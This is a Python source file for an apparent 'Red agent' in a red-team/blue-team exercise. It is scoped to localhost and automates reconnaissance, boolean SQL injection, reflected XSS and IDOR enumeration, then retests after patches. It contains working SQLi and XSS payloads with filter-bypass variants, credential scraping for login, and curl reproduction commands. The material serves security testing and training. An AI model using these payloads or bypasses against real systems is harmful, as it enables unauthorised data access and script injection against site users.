"""Red agent: autonomous recon and exploitation of a LOCAL test target.

Hard-scoped to loopback by `guard.assert_local_target`. Payloads are the standard
textbook probes (boolean SQLi, reflected-XSS markers, ID enumeration) and every
finding carries concrete evidence plus a reproduction command.
"""
from __future__ import annotations

import asyncio
import re
import secrets
import time
from html.parser import HTMLParser

import requests

from pathlib import Path

from . import config, evidence, events
from .base import AgentCore
from .guard import assert_local_target
from .protocol import Envelope, Out, new_case_id

UA = {"User-Agent": "RedAgent/1.0 (authorised local test)"}
TIMEOUT = 6

META = {
    "sqli": ("SQL injection", "critical", "CWE-89"),
    "xss": ("Reflected cross-site scripting", "medium", "CWE-79"),
    "idor": ("Broken object-level authorisation (IDOR)", "high", "CWE-639"),
}

SQLI_PRIMARY = "x%' OR '1'='1' --"
SQLI_VARIANTS = ["x%' oR '1'='1' --", "x%' OR 1=1 --", "x%'/**/OR/**/1=1--", "x%' OR 'a' LIKE 'a' --"]


def xss_payloads(nonce: str) -> tuple[str, list[str]]:
    primary = f"<script>alert('RB{nonce}')</script>"
    variants = [
        f"<img src=x onerror=alert('RB{nonce}')>",
        f"<svg onload=alert('RB{nonce}')>",
        f"<ScRiPt>alert('RB{nonce}')</ScRiPt>",
        f"<body onload=alert('RB{nonce}')>",
    ]
    return primary, variants


class _Page(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.links: list[str] = []
        self.forms: list[dict] = []
        self._form: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "form":
            self._form = {
                "action": a.get("action") or "/",
                "method": (a.get("method") or "get").lower(),
                "inputs": [],
            }
        elif tag in ("input", "textarea") and self._form is not None and a.get("name"):
            self._form["inputs"].append(a["name"])

    def handle_endtag(self, tag):
        if tag == "form" and self._form is not None:
            self.forms.append(self._form)
            self._form = None


# --------------------------------------------------------------------- probes
def _count(resp: requests.Response) -> int | None:
    try:
        return int(resp.json().get("count"))
    except Exception:
        return None


def probe_sqli(s: requests.Session, base: str, path: str, param: str, payloads: list[str]):
    baseline = s.get(base + path, params={param: "zzqq-nomatch"}, headers=UA, timeout=TIMEOUT)
    base_n = _count(baseline)
    if base_n is None:
        return None
    leak = None
    err = s.get(base + path, params={param: "'"}, headers=UA, timeout=TIMEOUT)
    if err.status_code >= 500 and re.search(r"(?i)unrecognized token|syntax error|database error", err.text):
        leak = err.json().get("error", "database error")
    for p in payloads:
        r = s.get(base + path, params={param: p}, headers=UA, timeout=TIMEOUT)
        n = _count(r)
        if r.status_code == 200 and n is not None and n > base_n:
            hidden = [
                row["name"] for row in r.json().get("results", [])
                if str(row.get("name", "")).startswith("INTERNAL")
            ]
            ev = f"boolean-based injection: {n} rows returned vs {base_n} for a non-matching term"
            if hidden:
                ev += f"; hidden records exposed: {', '.join(hidden)}"
            if leak:
                ev += f"; error probe leaked: {leak}"
            return {"payload": p, "evidence": ev}
    return None


def probe_xss(s: requests.Session, base: str, path: str, param: str, payloads: list[str]):
    for p in payloads:
        r = s.get(base + path, params={param: p}, headers=UA, timeout=TIMEOUT)
        if "text/html" in r.headers.get("Content-Type", "") and p in r.text:
            return {"payload": p, "evidence": "payload reflected unencoded in an HTML response (would execute in a browser)"}
    return None


def login(s: requests.Session, base: str, creds: tuple[str, str]) -> str | None:
    r = s.post(base + "/login", json={"username": creds[0], "password": creds[1]}, headers=UA, timeout=TIMEOUT)
    return r.json().get("token") if r.status_code == 200 else None


def probe_idor(s: requests.Session, base: str, creds: tuple[str, str], resource: str):
    token = login(s, base, creds)
    if not token:
        return None
    leaked = []
    for i in range(1, 13):
        r = s.get(f"{base}{resource}{i}", headers={**UA, "X-Token": token}, timeout=TIMEOUT)
        if r.status_code == 200:
            d = r.json()
            if d.get("owner") and d["owner"] != creds[0]:
                leaked.append(d)
    if not leaked:
        return None
    ids = ", ".join(str(d["id"]) for d in leaked)
    ex = leaked[0]
    ev = (f"authenticated as '{creds[0]}' but read {len(leaked)} objects owned by others "
          f"(ids {ids}); e.g. #{ex['id']} owner={ex['owner']} amount={ex.get('amount')}")
    return {"payload": f"GET {resource}{{1..12}} with {creds[0]}'s token", "evidence": ev}


# ---------------------------------------------------------------------- agent
class RedAgent(AgentCore):
    role = "red"

    def __init__(self, work_dir: Path | None = None):
        self.work_dir = work_dir

    def _recon(self, s: requests.Session, base: str) -> dict:
        r = s.get(base + "/", headers=UA, timeout=TIMEOUT)
        page = _Page()
        page.feed(r.text)
        m = re.search(r"Demo account:\s*(\w+)\s*/\s*([^<\s]+)", r.text)
        creds = (m.group(1), m.group(2)) if m else None
        resource = None
        for link in page.links:
            mm = re.match(r"(/api/\w+/)\d+$", link)
            if mm:
                resource = mm.group(1)
        get_params = [
            (f["action"], name) for f in page.forms if f["method"] == "get" for name in f["inputs"]
        ]
        return {"get_params": get_params, "creds": creds, "resource": resource,
                "forms": len(page.forms), "links": len(page.links)}

    def scan(self, target: str) -> tuple[list[dict], dict]:
        base = assert_local_target(target)
        s = requests.Session()
        recon = self._recon(s, base)
        events.emit("status", "red", f"Recon: {recon['forms']} forms, {recon['links']} links, "
                    f"{len(recon['get_params'])} injectable parameters mapped")
        nonce = secrets.token_hex(3)
        xss_primary, _ = xss_payloads(nonce)
        findings: list[dict] = []

        def add(vuln, endpoint, param, hit, repro):
            fid = f"F-{len(findings) + 1}"
            title, sev, cwe = META[vuln]
            findings.append({
                "id": fid, "vuln_type": vuln, "title": title, "severity": sev, "cwe": cwe,
                "endpoint": endpoint, "param": param, "payload": hit["payload"],
                "evidence": hit["evidence"], "repro": repro, "nonce": nonce,
            })
            events.emit("status", "red", f"{fid} {title} on {endpoint} ({sev})")

        for path, param in recon["get_params"]:
            events.emit("status", "red", f"Probing {path}?{param}= for SQL injection and XSS")
            hit = probe_sqli(s, base, path, param, [SQLI_PRIMARY])
            if hit:
                add("sqli", path, param, hit,
                    f"curl -G '{base}{path}' --data-urlencode \"{param}={hit['payload']}\"")
            hit = probe_xss(s, base, path, param, [xss_primary])
            if hit:
                add("xss", path, param, hit,
                    f"curl -G '{base}{path}' --data-urlencode \"{param}={hit['payload']}\"")
        if recon["creds"] and recon["resource"]:
            events.emit("status", "red", f"Logging in as {recon['creds'][0]} and enumerating {recon['resource']}N")
            hit = probe_idor(s, base, recon["creds"], recon["resource"])
            if hit:
                add("idor", recon["resource"] + "{id}", "id", hit,
                    f"curl -H 'X-Token: <alice-token>' {base}{recon['resource']}3")
        return findings, recon

    def retest(self, target: str, findings: list[dict]) -> list[dict]:
        """Adaptive attacker: original payload first, then known bypass variants."""
        base = assert_local_target(target)
        s = requests.Session()
        recon = self._recon(s, base)
        results = []
        for f in findings:
            v, attempts, hit = f["vuln_type"], 0, None
            if v == "sqli":
                payloads = [f["payload"]] + [p for p in SQLI_VARIANTS if p != f["payload"]]
                attempts = len(payloads)
                hit = probe_sqli(s, base, f["endpoint"], f["param"], payloads)
            elif v == "xss":
                primary, variants = xss_payloads(f.get("nonce") or secrets.token_hex(3))
                payloads = [primary] + variants
                attempts = len(payloads)
                hit = probe_xss(s, base, f["endpoint"], f["param"], payloads)
            elif v == "idor" and recon["creds"] and recon["resource"]:
                attempts = 12
                hit = probe_idor(s, base, recon["creds"], recon["resource"])
            results.append({
                "finding_id": f["id"], "vuln_type": v, "exploited": bool(hit), "attempts": attempts,
                "payload": hit["payload"] if hit else None,
                "evidence": hit["evidence"] if hit else f"{attempts} payload variants tried - none succeeded",
            })
            tag = "STILL EXPLOITABLE" if hit else "fixed"
            events.emit("status", "red", f"Retest {f['id']} ({v}): {tag}")
        return results

    async def handle(self, env: Envelope) -> list[Out]:
        if env.type == "scan_request":
            return await self._on_scan(env)
        if env.type == "retest_request":
            return await self._on_retest(env)
        return []

    async def _on_scan(self, env: Envelope) -> list[Out]:
        target = env.body.get("target") or config.TARGET_URL
        started = time.time()
        events.emit("status", "red", f"Scan requested by {env.requested_by}: {target}")
        findings, recon = await asyncio.to_thread(self.scan, target)
        evidence.save(env.case_id, "findings", findings, self.work_dir)
        body = {"target": target, "scan_started": started, "findings": findings,
                "recon": {k: recon[k] for k in ("forms", "links")}}
        out_env = Envelope(
            type="findings", case_id=env.case_id, frm="red", to="blue", round=0,
            body=evidence.redact(body), requested_by=env.requested_by,
        )
        lines = [f"- **{f['id']}** {f['title']} on `{f['endpoint']}` ({f['severity']})" for f in findings]
        summary = (f"Red here. Scanned `{target}` and exploited {len(findings)} issues "
                   f"(payloads and evidence kept in the local evidence store). Blue, please detect and fix:\n"
                   + "\n".join(lines))
        return [Out(out_env, ["blue"], summary, dashboard_body=body)]

    async def _on_retest(self, env: Envelope) -> list[Out]:
        target = env.body["target"]
        # The room message only names the findings; the payloads come from our own evidence store.
        stored = {f["id"]: f for f in evidence.load(env.case_id, "findings", [], self.work_dir)}
        findings = [{**f, **stored.get(f["id"], {})} for f in env.body["findings"]]
        events.emit("status", "red", f"Round {env.round}: retesting {len(findings)} findings after Blue's patches")
        results = await asyncio.to_thread(self.retest, target, findings)
        evidence.save(env.case_id, f"retest-r{env.round}", results, self.work_dir)
        body = {"target": target, "results": results}
        out_env = Envelope(
            type="retest_result", case_id=env.case_id, frm="red", to="referee", round=env.round,
            body=evidence.redact(body), requested_by=env.requested_by,
        )
        lines = [f"- **{r['finding_id']}** ({r['vuln_type']}): "
                 + ("STILL EXPLOITABLE (bypass recorded in the local evidence store)" if r["exploited"]
                    else "not exploitable")
                 for r in results]
        summary = f"Red here. Round {env.round} retest complete. Referee, your call:\n" + "\n".join(lines)
        return [Out(out_env, ["referee"], summary, dashboard_body=body)]


def make_scan_request(target: str, requested_by: str = "human") -> Envelope:
    return Envelope(type="scan_request", case_id=new_case_id(), frm="human", to="red",
                    body={"target": target}, requested_by=requested_by)
